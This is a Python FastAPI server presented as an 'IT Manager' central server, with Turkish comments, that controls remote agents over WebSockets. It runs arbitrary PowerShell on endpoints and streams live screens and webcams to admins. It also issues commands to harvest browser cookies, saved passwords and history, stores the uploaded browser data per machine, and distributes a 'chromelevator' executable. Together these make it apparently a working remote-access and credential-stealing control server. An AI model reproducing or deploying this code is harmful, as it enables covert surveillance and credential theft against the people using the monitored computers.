"""
IT Manager - Merkezi Sunucu v2.0
Yenilikler:
 - SQLite kalıcı depolama (kategoriler, özel isimler, ayarlar)
 - Kategori sistemi (otomatik & manuel uygulama)
 - Agent auto-update (versiyon kontrolü + dosya dağıtımı)
 - Canlı ekran stream (WebSocket üzerinden MJPEG benzeri)
 - Periyodik screenshot kayıt
"""

import asyncio
import json
import uuid
import os
import sqlite3
import hashlib
import threading
from datetime import datetime
from typing import Dict, Optional, Set
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException, Depends, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from fastapi.responses import FileResponse, JSONResponse
from pathlib import Path
import uvicorn

BASE_DIR = Path(__file__).resolve().parent

app = FastAPI(title="IT Manager Server", version="2.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ─── Config ────────────────────────────────────────────────────────────────
ADMIN_TOKEN  = os.environ.get("ADMIN_TOKEN",  "admin_secret_token_degistir")
AGENT_TOKEN  = os.environ.get("AGENT_TOKEN",  "agent_secret_token_degistir")
AGENT_VERSION = "5.3.0"   # Bu versiyon numarasını her agent.py güncellemesinde artır
AGENT_FILE    = Path(__file__).parent / "agent.py"
DB_FILE       = Path(__file__).parent / "it_manager.db"
SCREENSHOTS_DIR = Path(__file__).parent / "screenshots"
SCREENSHOTS_DIR.mkdir(exist_ok=True)

security = HTTPBearer(auto_error=False)

def verify_admin(credentials: HTTPAuthorizationCredentials = Depends(security)):
    if not credentials or credentials.credentials != ADMIN_TOKEN:
        raise HTTPException(status_code=401, detail="Yetkisiz erişim")
    return True

# ─── SQLite DB ──────────────────────────────────────────────────────────────
db_lock = threading.Lock()

def get_db():
    conn = sqlite3.connect(str(DB_FILE), check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as conn:
        conn.executescript("""
        CREATE TABLE IF NOT EXISTS agents (
            agent_id      TEXT PRIMARY KEY,
            custom_name   TEXT DEFAULT '',
            category_id   TEXT DEFAULT '',
            first_seen    TEXT,
            notes         TEXT DEFAULT '',
            last_seen_ts  TEXT DEFAULT '',
            agent_version TEXT DEFAULT ''
        );

        CREATE TABLE IF NOT EXISTS categories (
            id          TEXT PRIMARY KEY,
            name        TEXT NOT NULL,
            color       TEXT DEFAULT '#1f6feb',
            description TEXT DEFAULT '',
            created_at  TEXT
        );

        CREATE TABLE IF NOT EXISTS category_policies (
            id          TEXT PRIMARY KEY,
            category_id TEXT NOT NULL,
            policy_type TEXT NOT NULL,
            policy_data TEXT NOT NULL,
            created_at  TEXT,
            FOREIGN KEY (category_id) REFERENCES categories(id) ON DELETE CASCADE
        );

        CREATE TABLE IF NOT EXISTS screenshots (
            id          TEXT PRIMARY KEY,
            agent_id    TEXT NOT NULL,
            filepath    TEXT NOT NULL,
            taken_at    TEXT NOT NULL,
            width       INTEGER,
            height      INTEGER
        );
        """)
        conn.commit()

init_db()

# ─── DB Migration (mevcut veritabanı için yeni sütunlar) ────────────────────
def _migrate_db():
    with get_db() as conn:
        for col, default in [("last_seen_ts", "''"), ("agent_version", "''"), ("sysinfo_json", "''")]:
            try:
                conn.execute(f"ALTER TABLE agents ADD COLUMN {col} TEXT DEFAULT {default}")
                conn.commit()
            except Exception:
                pass  # Sütun zaten var
        # policy_status tablosu — agent bağlanınca otomatik kontrol sonuçları
        conn.executescript("""
        CREATE TABLE IF NOT EXISTS policy_status (
            agent_id    TEXT NOT NULL,
            policy_name TEXT NOT NULL,
            is_active   INTEGER NOT NULL DEFAULT 0,
            checked_at  TEXT NOT NULL,
            PRIMARY KEY (agent_id, policy_name)
        );
        """)
        conn.commit()

_migrate_db()


# ─── Policy Status DB Yardımcıları ──────────────────────────────────────────
def db_save_policy_status(agent_id: str, status_map: dict):
    """check_registry_policies sonucunu DB'ye kaydeder."""
    now = datetime.now().isoformat()
    with db_lock:
        with get_db() as conn:
            for policy_name, is_active in status_map.items():
                conn.execute(
                    """INSERT INTO policy_status (agent_id, policy_name, is_active, checked_at)
                       VALUES (?,?,?,?)
                       ON CONFLICT(agent_id, policy_name) DO UPDATE SET
                           is_active=excluded.is_active,
                           checked_at=excluded.checked_at""",
                    (agent_id, policy_name, 1 if is_active else 0, now)
                )
            conn.commit()


def db_get_policy_status(agent_id: str) -> dict:
    """DB'deki son kaydedilmiş policy durumlarını döner: {policy_name: True/False}"""
    with get_db() as conn:
        rows = conn.execute(
            "SELECT policy_name, is_active FROM policy_status WHERE agent_id=?",
            (agent_id,)
        ).fetchall()
    return {row["policy_name"]: bool(row["is_active"]) for row in rows}

# ─── Bağlı Agent'lar ────────────────────────────────────────────────────────
connected_agents: Dict[str, WebSocket]       = {}
agent_info:       Dict[str, dict]            = {}
pending_responses: Dict[str, asyncio.Future] = {}
chunk_buffers: Dict[str, list] = {}  # cmd_id -> list of chunks
# Canlı stream izleyiciler: agent_id -> set of admin websockets
live_viewers: Dict[str, Set[WebSocket]]      = {}
# Kamera stream izleyiciler: (agent_id, camera_index) -> set of admin websockets
camera_viewers: Dict[tuple, Set[WebSocket]]  = {}
# Admin stream websocket'ler
admin_stream_ws: Dict[str, WebSocket]        = {}  # stream_id -> ws
# Agent kamera listesi: agent_id -> [{"index": 0, "name": "Kamera 0"}, ...]
agent_cameras: Dict[str, list]               = {}
# Elevator canlı log kuyruğu: cmd_id -> [{"line":..,"pct":..}]
elevator_log_queue: Dict[str, list]          = {}

# ─── DB Yardımcıları ────────────────────────────────────────────────────────
def db_get_agent(agent_id: str) -> dict:
    with get_db() as conn:
        row = conn.execute(
            "SELECT * FROM agents WHERE agent_id=?", (agent_id,)
        ).fetchone()
        return dict(row) if row else {}

def db_upsert_agent(agent_id: str):
    with get_db() as conn:
        existing = conn.execute(
            "SELECT agent_id FROM agents WHERE agent_id=?", (agent_id,)
        ).fetchone()
        if not existing:
            conn.execute(
                "INSERT INTO agents (agent_id, custom_name, category_id, first_seen, notes) "
                "VALUES (?,?,?,?,?)",
                (agent_id, '', '', datetime.now().isoformat(), '')
            )
            conn.commit()

def db_get_category(cat_id: str) -> dict:
    with get_db() as conn:
        row = conn.execute(
            "SELECT * FROM categories WHERE id=?", (cat_id,)
        ).fetchone()
        return dict(row) if row else {}

def db_get_category_policies(cat_id: str) -> list:
    with get_db() as conn:
        rows = conn.execute(
            "SELECT * FROM category_policies WHERE category_id=?", (cat_id,)
        ).fetchall()
        return [dict(r) for r in rows]

# ─── Otomatik Policy Kontrol (agent bağlanınca) ─────────────────────────────
async def _auto_check_policies(agent_id: str):
    """
    Agent bağlanınca 3 saniye bekle (sysinfo gelmesini bekle),
    sonra check_registry_policies çalıştır ve sonucu DB'ye kaydet.
    Agent bağlı kaldıkça her 60 saniyede bir tekrarlar.
    """
    await asyncio.sleep(3)  # Agent'ın hazır olmasını bekle

    while agent_id in connected_agents:
        try:
            cmd_id  = str(uuid.uuid4())
            payload = json.dumps({
                "type":     "command",
                "cmd_id":   cmd_id,
                "cmd_type": "check_registry_policies",
                "command":  "",
            })
            loop   = asyncio.get_event_loop()
            future = loop.create_future()
            pending_responses[cmd_id] = future

            if agent_id not in connected_agents:
                break
            await connected_agents[agent_id].send_text(payload)

            try:
                output = await asyncio.wait_for(future, timeout=60.0)
                try:
                    status_map = json.loads(output)
                    if isinstance(status_map, dict):
                        db_save_policy_status(agent_id, status_map)
                        # Bellekteki agent_info'ya da ekle
                        if agent_id in agent_info:
                            agent_info[agent_id]["policy_status"]     = status_map
                            agent_info[agent_id]["policy_checked_at"] = datetime.now().isoformat()
                        print(f"[POLICY] {agent_id}: {sum(1 for v in status_map.values() if v)} aktif / {len(status_map)} toplam politika")
                except Exception as parse_err:
                    print(f"[POLICY] {agent_id}: parse hatası — {parse_err}")
            except asyncio.TimeoutError:
                pending_responses.pop(cmd_id, None)
                print(f"[POLICY] {agent_id}: kontrol zaman aşımı")
            except Exception as e:
                print(f"[POLICY] {agent_id}: kontrol hatası — {e}")

        except Exception as e:
            print(f"[POLICY] {agent_id}: genel hata — {e}")

        # 60 saniye bekle, sonra tekrar kontrol et
        await asyncio.sleep(60)


# ─── WebSocket: Agent ───────────────────────────────────────────────────────
@app.websocket("/ws/agent/{agent_id}")
async def agent_websocket(websocket: WebSocket, agent_id: str, token: str = ""):
    if token != AGENT_TOKEN:
        await websocket.close(code=4001)
        return

    await websocket.accept()
    connected_agents[agent_id] = websocket
    db_upsert_agent(agent_id)
    print(f"[+] Agent bağlandı: {agent_id} | Toplam online: {len(connected_agents)}")

    # Agent bağlanınca arka planda otomatik policy kontrolü başlat
    asyncio.create_task(_auto_check_policies(agent_id))

    try:
        async for raw in websocket.iter_text():
            msg = json.loads(raw)
            msg_type = msg.get("type")

            if msg_type == "sysinfo":
                db_info = db_get_agent(agent_id)
                now_ts  = datetime.now().isoformat()
                sysinfo_data = msg.get("data", {})
                av      = sysinfo_data.get("agent_version", "")
                agent_info[agent_id] = {
                    **sysinfo_data,
                    "last_seen": now_ts,
                    "online": True,
                    "custom_name": db_info.get("custom_name", ""),
                    "category_id": db_info.get("category_id", ""),
                    "notes":       db_info.get("notes", ""),
                }
                # DB'ye son aktif zaman, versiyon ve tam sysinfo kaydet
                with db_lock:
                    with get_db() as conn:
                        conn.execute(
                            "UPDATE agents SET last_seen_ts=?, agent_version=?, sysinfo_json=? WHERE agent_id=?",
                            (now_ts, av, json.dumps(sysinfo_data, ensure_ascii=False), agent_id)
                        )
                        conn.commit()

            elif msg_type == "cmd_response_chunk":
                cmd_id = msg.get("cmd_id")
                idx    = msg.get("idx", 0)
                total  = msg.get("total", 1)
                chunk  = msg.get("chunk", "")
                if cmd_id:
                    if cmd_id not in chunk_buffers:
                        chunk_buffers[cmd_id] = [None] * total
                    chunk_buffers[cmd_id][idx] = chunk
                    if all(c is not None for c in chunk_buffers[cmd_id]):
                        full_output = "".join(chunk_buffers.pop(cmd_id))
                        if cmd_id in pending_responses:
                            future = pending_responses.pop(cmd_id)
                            if not future.done():
                                future.set_result(full_output)

            elif msg_type == "cmd_response":
                cmd_id = msg.get("cmd_id")
                if cmd_id and cmd_id in pending_responses:
                    future = pending_responses.pop(cmd_id)
                    if not future.done():
                        future.set_result(msg.get("output", ""))

            elif msg_type == "policy_status_update":
                # Agent bağlanınca otomatik gönderilen policy durumu
                status_map = msg.get("data", {})
                if isinstance(status_map, dict) and status_map:
                    db_save_policy_status(agent_id, status_map)
                    if agent_id in agent_info:
                        agent_info[agent_id]["policy_status"]     = status_map
                        agent_info[agent_id]["policy_checked_at"] = datetime.now().isoformat()
                    aktif = sum(1 for v in status_map.values() if v)
                    print(f"[POLICY] {agent_id}: {aktif}/{len(status_map)} aktif politika (otomatik güncelleme)")

            elif msg_type == "elevator_log":
                cmd_id = msg.get("cmd_id", "")
                if cmd_id:
                    if cmd_id not in elevator_log_queue:
                        elevator_log_queue[cmd_id] = []
                    elevator_log_queue[cmd_id].append({
                        "line": msg.get("line", ""),
                        "pct":  msg.get("pct", -1),
                    })

            # Canlı ekran frame'i → izleyen adminlere dağıt
            elif msg_type == "live_frame":
                viewers = live_viewers.get(agent_id, set())
                dead = set()
                for admin_ws in viewers:
                    try:
                        await admin_ws.send_text(json.dumps({
                            "type":     "live_frame",
                            "agent_id": agent_id,
                            "data":     msg.get("data", ""),
                            "ts":       datetime.now().isoformat(),
                        }))
                    except Exception:
                        dead.add(admin_ws)
                live_viewers[agent_id] -= dead

            # Periyodik screenshot kayıt
            elif msg_type == "periodic_screenshot":
                img_data = msg.get("data", "")
                if img_data:
                    import base64
                    ts       = datetime.now().strftime("%Y%m%d_%H%M%S")
                    safe_id  = agent_id.replace("/", "_")
                    filepath = SCREENSHOTS_DIR / f"{safe_id}_{ts}.png"
                    try:
                        filepath.write_bytes(base64.b64decode(img_data))
                        with get_db() as conn:
                            conn.execute(
                                "INSERT INTO screenshots (id,agent_id,filepath,taken_at) VALUES (?,?,?,?)",
                                (str(uuid.uuid4()), agent_id, str(filepath), datetime.now().isoformat())
                            )
                            conn.commit()
                    except Exception as e:
                        print(f"Screenshot kayıt hatası: {e}")

            # Kamera listesi agent'tan geldi
            elif msg_type == "camera_list":
                agent_cameras[agent_id] = msg.get("cameras", [])
                print(f"[CAM] {agent_id}: {len(agent_cameras[agent_id])} kamera")

            # Kamera frame'i → izleyen adminlere dağıt
            elif msg_type == "camera_frame":
                cam_idx = msg.get("camera_index", 0)
                key     = (agent_id, cam_idx)
                viewers = camera_viewers.get(key, set())
                dead    = set()
                for admin_ws in viewers:
                    try:
                        await admin_ws.send_text(json.dumps({
                            "type":         "camera_frame",
                            "agent_id":     agent_id,
                            "camera_index": cam_idx,
                            "data":         msg.get("data", ""),
                            "ts":           datetime.now().isoformat(),
                        }))
                    except Exception:
                        dead.add(admin_ws)
                camera_viewers[key] -= dead

    except WebSocketDisconnect:
        pass
    finally:
        connected_agents.pop(agent_id, None)
        if agent_id in agent_info:
            agent_info[agent_id]["online"]    = False
            agent_info[agent_id]["last_seen"] = datetime.now().isoformat()
        # Bu agent için bekleyen tüm future'ları iptal et (bağlantı koptu)
        to_cancel = [cmd_id for cmd_id, fut in list(pending_responses.items()) if not fut.done()]
        for cmd_id in to_cancel:
            fut = pending_responses.pop(cmd_id, None)
            if fut and not fut.done():
                try:
                    fut.set_exception(ConnectionError(f"Agent {agent_id} bağlantısı kesildi"))
                except Exception:
                    pass
        # Canlı izlemeyi durdur
        live_viewers.pop(agent_id, None)
        # Kamera izleyicilerini temizle
        keys_to_remove = [k for k in camera_viewers if k[0] == agent_id]
        for k in keys_to_remove:
            camera_viewers.pop(k, None)
        agent_cameras.pop(agent_id, None)
        print(f"[-] Agent ayrıldı: {agent_id} | Toplam online: {len(connected_agents)}")

# ─── WebSocket: Admin Canlı Ekran ───────────────────────────────────────────
@app.websocket("/ws/admin/live/{agent_id}")
async def admin_live_stream(websocket: WebSocket, agent_id: str, token: str = ""):
    if token != ADMIN_TOKEN:
        await websocket.close(code=4001)
        return

    await websocket.accept()

    # Bu admin'i izleyiciler listesine ekle
    if agent_id not in live_viewers:
        live_viewers[agent_id] = set()
    live_viewers[agent_id].add(websocket)

    # Agent'a canlı stream başlat komutu gönder
    if agent_id in connected_agents:
        await connected_agents[agent_id].send_text(json.dumps({
            "type": "start_live_stream"
        }))
        print(f"[LIVE] Admin bağlandı → {agent_id}")

    try:
        async for _ in websocket.iter_text():
            pass  # Admin'den mesaj beklemiyoruz (sadece frame alıyor)
    except WebSocketDisconnect:
        pass
    finally:
        if agent_id in live_viewers:
            live_viewers[agent_id].discard(websocket)
            # Son izleyici de ayrıldıysa stream'i durdur
            if not live_viewers[agent_id] and agent_id in connected_agents:
                try:
                    await connected_agents[agent_id].send_text(json.dumps({
                        "type": "stop_live_stream"
                    }))
                except Exception:
                    pass
        print(f"[LIVE] Admin ayrıldı ← {agent_id}")

# ─── REST API: Agents ────────────────────────────────────────────────────────
@app.get("/api/agents", dependencies=[Depends(verify_admin)])
async def list_agents():
    result = []
    for aid, info in agent_info.items():
        result.append({"agent_id": aid, "online": aid in connected_agents, **info})
    # DB'de kayıtlı ama şu an offline olanları da ekle
    with get_db() as conn:
        rows = conn.execute("SELECT * FROM agents").fetchall()
        known = {r["agent_id"] for r in rows}
        for r in rows:
            if r["agent_id"] not in agent_info:
                saved_sysinfo = {}
                try:
                    if r["sysinfo_json"]:
                        saved_sysinfo = json.loads(r["sysinfo_json"])
                except Exception:
                    pass
                result.append({
                    "agent_id":      r["agent_id"],
                    "online":        False,
                    "custom_name":   r["custom_name"] or "",
                    "category_id":   r["category_id"] or "",
                    "notes":         r["notes"] or "",
                    "hostname":      saved_sysinfo.get("hostname") or (r["agent_id"].split("_")[0] if "_" in r["agent_id"] else r["agent_id"]),
                    "last_seen":     r["last_seen_ts"] or "",
                    "agent_version": r["agent_version"] or "",
                    **{k: v for k, v in saved_sysinfo.items() if k not in ("hostname", "last_seen", "agent_version")},
                })
    return result

@app.delete("/api/agents/{agent_id}", dependencies=[Depends(verify_admin)])
async def delete_agent(agent_id: str):
    """Offline agent'ı DB'den ve bellekten tamamen siler."""
    if agent_id in connected_agents:
        raise HTTPException(400, "Online agent silinemez; önce bağlantısını kesin.")
    with get_db() as conn:
        conn.execute("DELETE FROM policy_status WHERE agent_id=?", (agent_id,))
        conn.execute("DELETE FROM screenshots WHERE agent_id=?", (agent_id,))
        conn.execute("DELETE FROM agents WHERE agent_id=?", (agent_id,))
        conn.commit()
    agent_info.pop(agent_id, None)
    return {"ok": True}

@app.patch("/api/agents/{agent_id}", dependencies=[Depends(verify_admin)])
async def update_agent(agent_id: str, request: Request):
    body = await request.json()
    fields = []
    values = []
    if "custom_name" in body:
        fields.append("custom_name=?"); values.append(body["custom_name"])
    if "category_id" in body:
        fields.append("category_id=?"); values.append(body["category_id"])
    if "notes" in body:
        fields.append("notes=?"); values.append(body["notes"])
    if not fields:
        raise HTTPException(400, "Güncelleme alanı yok")
    values.append(agent_id)
    with get_db() as conn:
        conn.execute(f"UPDATE agents SET {', '.join(fields)} WHERE agent_id=?", values)
        conn.commit()
    # Bellekteki bilgiyi de güncelle
    if agent_id in agent_info:
        for k, v in body.items():
            agent_info[agent_id][k] = v
    return {"ok": True}

@app.get("/api/policy_status/{agent_id}", dependencies=[Depends(verify_admin)])
async def get_policy_status(agent_id: str):
    """
    DB'deki son kaydedilmiş policy durumlarını döner.
    Agent çevrimdışıyken bile son bilinen durumu gösterir.
    """
    db_status = db_get_policy_status(agent_id)
    # Bellekte güncel veri varsa onu tercih et
    mem_status = {}
    if agent_id in agent_info:
        mem_status = agent_info[agent_id].get("policy_status", {})
        checked_at = agent_info[agent_id].get("policy_checked_at", "")
    else:
        # DB'den checked_at al
        with get_db() as conn:
            row = conn.execute(
                "SELECT checked_at FROM policy_status WHERE agent_id=? ORDER BY checked_at DESC LIMIT 1",
                (agent_id,)
            ).fetchone()
        checked_at = row["checked_at"] if row else ""

    final = {**db_status, **mem_status}  # bellek DB'yi ezer
    return {
        "agent_id":   agent_id,
        "status":     final,
        "checked_at": checked_at,
        "source":     "memory" if mem_status else "db",
        "online":     agent_id in connected_agents,   # ← YENİ: panel offline kontrolü için
    }


@app.post("/api/policy_status/{agent_id}/refresh", dependencies=[Depends(verify_admin)])
async def refresh_policy_status(agent_id: str):
    """
    Admin paneli isteğiyle anlık policy kontrolü tetikler (mevcut check_registry_policies çağrısına ek).
    Sonucu DB'ye kaydeder ve döner.
    """
    if agent_id not in connected_agents:
        # Çevrimdışı: DB'deki son durumu döndür
        db_status = db_get_policy_status(agent_id)
        return {"status": db_status, "source": "db_cached", "online": False}

    asyncio.create_task(_auto_check_policies_once(agent_id))
    return {"ok": True, "message": "Kontrol başlatıldı"}


async def _auto_check_policies_once(agent_id: str):
    """Tek seferlik policy kontrolü — admin refresh butonundan tetiklenir."""
    try:
        cmd_id  = str(uuid.uuid4())
        payload = json.dumps({
            "type":     "command",
            "cmd_id":   cmd_id,
            "cmd_type": "check_registry_policies",
            "command":  "",
        })
        loop   = asyncio.get_event_loop()
        future = loop.create_future()
        pending_responses[cmd_id] = future

        if agent_id not in connected_agents:
            return
        await connected_agents[agent_id].send_text(payload)

        output = await asyncio.wait_for(future, timeout=60.0)
        status_map = json.loads(output)
        if isinstance(status_map, dict):
            db_save_policy_status(agent_id, status_map)
            if agent_id in agent_info:
                agent_info[agent_id]["policy_status"]     = status_map
                agent_info[agent_id]["policy_checked_at"] = datetime.now().isoformat()
    except Exception as e:
        print(f"[POLICY-ONCE] {agent_id}: {e}")


@app.post("/api/policy_status/{agent_id}/save", dependencies=[Depends(verify_admin)])
async def save_policy_status_from_panel(agent_id: str, request: Request):
    """
    Admin panelinin canlı kontrol sonucunu DB'ye kaydetmesi için.
    tab_policies Yenile butonu check_registry_policies komutu çalıştırdıktan
    sonra sonucu buraya POST eder — DB her zaman güncel kalır.
    """
    body = await request.json()
    status_map = body.get("status", {})
    if not isinstance(status_map, dict):
        raise HTTPException(400, "status dict olmali")
    db_save_policy_status(agent_id, status_map)
    if agent_id in agent_info:
        agent_info[agent_id]["policy_status"]     = status_map
        agent_info[agent_id]["policy_checked_at"] = datetime.now().isoformat()
    return {"ok": True, "saved": len(status_map)}


@app.post("/api/command/{agent_id}", dependencies=[Depends(verify_admin)])
async def send_command(agent_id: str, request: Request):
    body = await request.json()
    if agent_id not in connected_agents:
        raise HTTPException(503, f"Agent çevrimdışı: {agent_id} — önce makinede launcher.py çalıştırın")

    cmd_id   = body.get("cmd_id_hint") or str(uuid.uuid4())
    cmd_type = body.get("type", "powershell")

    payload = json.dumps({
        "type":       "command",
        "cmd_id":     cmd_id,
        "cmd_type":   cmd_type,
        "command":    body.get("command", ""),
        "data":       body.get("data", ""),
        "target_dir": body.get("target_dir", ""),
        "cwd":        body.get("cwd", ""),
    })

    loop   = asyncio.get_event_loop()
    future = loop.create_future()
    pending_responses[cmd_id] = future

    await connected_agents[agent_id].send_text(payload)

    # elevator_scan / tester_scan uzun sürebilir; admin panel 300s bekliyor → eşleştir
    timeout = 300.0 if cmd_type in ("elevator_scan", "tester_scan", "apply_registry_policy") else \
              120.0 if cmd_type in ("upload_file", "get_cookies", "get_cookies_selenium", "get_saved_passwords", "copy_to_data", "check_registry_policies", "get_browser_history", "get_processes", "get_installed") else \
               30.0 if cmd_type == "get_screenshot" else 45.0
    try:
        output = await asyncio.wait_for(future, timeout=timeout)
        return {"cmd_id": cmd_id, "output": output, "success": True}
    except asyncio.TimeoutError:
        pending_responses.pop(cmd_id, None)
        raise HTTPException(408, "Komut zaman aşımına uğradı")
    except ConnectionError as e:
        pending_responses.pop(cmd_id, None)
        raise HTTPException(503, f"Agent bağlantısı kesildi: {e}")

@app.get("/api/sysinfo/{agent_id}", dependencies=[Depends(verify_admin)])
async def get_sysinfo(agent_id: str):
    if agent_id not in agent_info:
        raise HTTPException(404, "Agent bulunamadı")
    return agent_info[agent_id]

@app.post("/api/refresh/{agent_id}", dependencies=[Depends(verify_admin)])
async def refresh_sysinfo(agent_id: str):
    if agent_id not in connected_agents:
        raise HTTPException(503, f"Agent çevrimdışı: {agent_id}")
    await connected_agents[agent_id].send_text(json.dumps({"type": "request_sysinfo"}))
    return {"status": "ok"}

# ─── REST API: Kategoriler ───────────────────────────────────────────────────
@app.get("/api/categories", dependencies=[Depends(verify_admin)])
async def list_categories():
    with get_db() as conn:
        cats = conn.execute("SELECT * FROM categories ORDER BY name").fetchall()
        result = []
        for c in cats:
            policies = conn.execute(
                "SELECT * FROM category_policies WHERE category_id=?", (c["id"],)
            ).fetchall()
            member_count = conn.execute(
                "SELECT COUNT(*) as cnt FROM agents WHERE category_id=?", (c["id"],)
            ).fetchone()["cnt"]
            result.append({
                **dict(c),
                "policies":     [dict(p) for p in policies],
                "member_count": member_count,
            })
        return result

@app.post("/api/categories", dependencies=[Depends(verify_admin)])
async def create_category(request: Request):
    body = await request.json()
    cat_id = str(uuid.uuid4())
    with get_db() as conn:
        conn.execute(
            "INSERT INTO categories (id,name,color,description,created_at) VALUES (?,?,?,?,?)",
            (cat_id, body["name"], body.get("color","#1f6feb"),
             body.get("description",""), datetime.now().isoformat())
        )
        conn.commit()
    return {"id": cat_id, "name": body["name"]}

@app.patch("/api/categories/{cat_id}", dependencies=[Depends(verify_admin)])
async def update_category(cat_id: str, request: Request):
    body = await request.json()
    fields = []; values = []
    for f in ["name","color","description"]:
        if f in body:
            fields.append(f"{f}=?"); values.append(body[f])
    if fields:
        values.append(cat_id)
        with get_db() as conn:
            conn.execute(f"UPDATE categories SET {', '.join(fields)} WHERE id=?", values)
            conn.commit()
    return {"ok": True}

@app.delete("/api/categories/{cat_id}", dependencies=[Depends(verify_admin)])
async def delete_category(cat_id: str):
    with get_db() as conn:
        conn.execute("UPDATE agents SET category_id='' WHERE category_id=?", (cat_id,))
        conn.execute("DELETE FROM category_policies WHERE category_id=?", (cat_id,))
        conn.execute("DELETE FROM categories WHERE id=?", (cat_id,))
        conn.commit()
    return {"ok": True}

# ─── Kategori Politikaları ───────────────────────────────────────────────────
@app.get("/api/categories/{cat_id}/policies", dependencies=[Depends(verify_admin)])
async def get_policies(cat_id: str):
    return db_get_category_policies(cat_id)

@app.post("/api/categories/{cat_id}/policies", dependencies=[Depends(verify_admin)])
async def set_policy(cat_id: str, request: Request):
    body = await request.json()
    # Aynı türde varsa güncelle, yoksa ekle
    with get_db() as conn:
        existing = conn.execute(
            "SELECT id FROM category_policies WHERE category_id=? AND policy_type=?",
            (cat_id, body["policy_type"])
        ).fetchone()
        if existing:
            conn.execute(
                "UPDATE category_policies SET policy_data=? WHERE id=?",
                (json.dumps(body.get("policy_data", {})), existing["id"])
            )
        else:
            conn.execute(
                "INSERT INTO category_policies (id,category_id,policy_type,policy_data,created_at) VALUES (?,?,?,?,?)",
                (str(uuid.uuid4()), cat_id, body["policy_type"],
                 json.dumps(body.get("policy_data", {})), datetime.now().isoformat())
            )
        conn.commit()
    return {"ok": True}

@app.delete("/api/categories/{cat_id}/policies/{policy_type}", dependencies=[Depends(verify_admin)])
async def delete_policy(cat_id: str, policy_type: str):
    with get_db() as conn:
        conn.execute(
            "DELETE FROM category_policies WHERE category_id=? AND policy_type=?",
            (cat_id, policy_type)
        )
        conn.commit()
    return {"ok": True}

# ─── Kategori Uygula (Manuel) ────────────────────────────────────────────────
@app.post("/api/categories/{cat_id}/apply", dependencies=[Depends(verify_admin)])
async def apply_category_to_all(cat_id: str):
    """Kategorideki tüm politikaları, o kategorideki tüm online agent'lara gönder"""
    policies = db_get_category_policies(cat_id)
    if not policies:
        return {"ok": True, "message": "Uygulanacak politika yok", "applied": 0}

    with get_db() as conn:
        members = conn.execute(
            "SELECT agent_id FROM agents WHERE category_id=?", (cat_id,)
        ).fetchall()

    applied = 0
    errors  = []
    for member in members:
        aid = member["agent_id"]
        if aid not in connected_agents:
            continue
        for policy in policies:
            try:
                await _apply_single_policy(aid, policy)
                applied += 1
            except Exception as e:
                errors.append(f"{aid}: {e}")

    return {"ok": True, "applied": applied, "errors": errors}

@app.post("/api/agents/{agent_id}/apply_category", dependencies=[Depends(verify_admin)])
async def apply_category_to_agent(agent_id: str):
    """Tek bir agent'a kendi kategorisinin politikalarını uygula"""
    db_agent = db_get_agent(agent_id)
    cat_id   = db_agent.get("category_id", "")
    if not cat_id:
        return {"ok": False, "message": "Agent'ın kategorisi yok"}
    if agent_id not in connected_agents:
        return {"ok": False, "message": "Agent çevrimiçi değil"}

    policies = db_get_category_policies(cat_id)
    applied  = 0
    for policy in policies:
        try:
            await _apply_single_policy(agent_id, policy)
            applied += 1
        except Exception as e:
            print(f"Policy apply error: {e}")

    return {"ok": True, "applied": applied}

async def _apply_single_policy(agent_id: str, policy: dict):
    """Tek bir politikayı agent'a gönder"""
    ptype = policy["policy_type"]
    pdata = json.loads(policy["policy_data"]) if isinstance(policy["policy_data"], str) else policy["policy_data"]

    cmd_id  = str(uuid.uuid4())
    loop    = asyncio.get_event_loop()
    future  = loop.create_future()
    pending_responses[cmd_id] = future

    payload = json.dumps({
        "type":     "command",
        "cmd_id":   cmd_id,
        "cmd_type": ptype,
        "command":  pdata.get("command", ""),
        "data":     pdata.get("data", ""),
    })
    await connected_agents[agent_id].send_text(payload)

    try:
        await asyncio.wait_for(future, timeout=15.0)
    except asyncio.TimeoutError:
        pending_responses.pop(cmd_id, None)

# ─── Data Upload (Elevator Scan) ─────────────────────────────────────────────
@app.post("/api/data_upload")
async def data_upload(request: Request):
    """
    Agent'tan gelen tarama dosyalarını kaydeder.
    Konum: Data/{agent_name}/{browser}/{filename}
    Auth: Bearer AGENT_TOKEN
    """
    auth_header = request.headers.get("Authorization", "")
    if auth_header != f"Bearer {AGENT_TOKEN}":
        raise HTTPException(401, "Yetkisiz")

    body = await request.json()
    agent_name = body.get("agent_name", "unknown").strip()
    browser    = body.get("browser", "unknown").strip()
    filename   = body.get("filename", "dosya").strip()
    b64data    = body.get("data", "")

    if not b64data:
        raise HTTPException(400, "data boş")

    import base64 as _b64, re as _re
    # Güvenli isim
    safe_agent   = _re.sub(r'[\/:*?"<>|]', "_", agent_name)
    # Filename içindeki alt dizinlere izin ver ama path traversal engelle
    safe_filename = Path(filename)
    safe_parts    = [p for p in safe_filename.parts if p not in ("", ".", "..")]
    if not safe_parts:
        safe_parts = ["dosya"]

    dest = BASE_DIR / "Data" / safe_agent / Path(*safe_parts)
    dest.parent.mkdir(parents=True, exist_ok=True)
    dest.write_bytes(_b64.b64decode(b64data))

    return JSONResponse({"ok": True, "path": str(dest)})


# ─── Elevator Canlı Log ──────────────────────────────────────────────────────
@app.get("/api/elevator_log/{cmd_id}", dependencies=[Depends(verify_admin)])
async def get_elevator_log(cmd_id: str):
    """Admin panel bu endpoint'i poll ederek canlı log satırlarını alır."""
    lines = elevator_log_queue.pop(cmd_id, [])
    return {"lines": lines}


# ─── Agent Auto-Update ───────────────────────────────────────────────────────
@app.get("/api/agent/version")
async def get_agent_version(token: str = ""):
    if token != AGENT_TOKEN:
        raise HTTPException(401, "Yetkisiz")
    return {"version": AGENT_VERSION}

@app.get("/api/agent/tool")
async def download_tool(name: str = "", token: str = ""):
    """
    Agent'a programs/ klasöründeki araçları (exe) gönderir.
    Örnek: GET /api/agent/tool?name=chromelevator_x64.exe&token=...
    """
    if token != AGENT_TOKEN:
        raise HTTPException(401, "Yetkisiz")
    if not name or "/" in name or "\\" in name or ".." in name:
        raise HTTPException(400, "Geçersiz dosya adı")
    tool_path = BASE_DIR / "programs" / name
    if not tool_path.exists():
        raise HTTPException(404, f"{name} bulunamadı")
    return FileResponse(str(tool_path), filename=name, media_type="application/octet-stream")

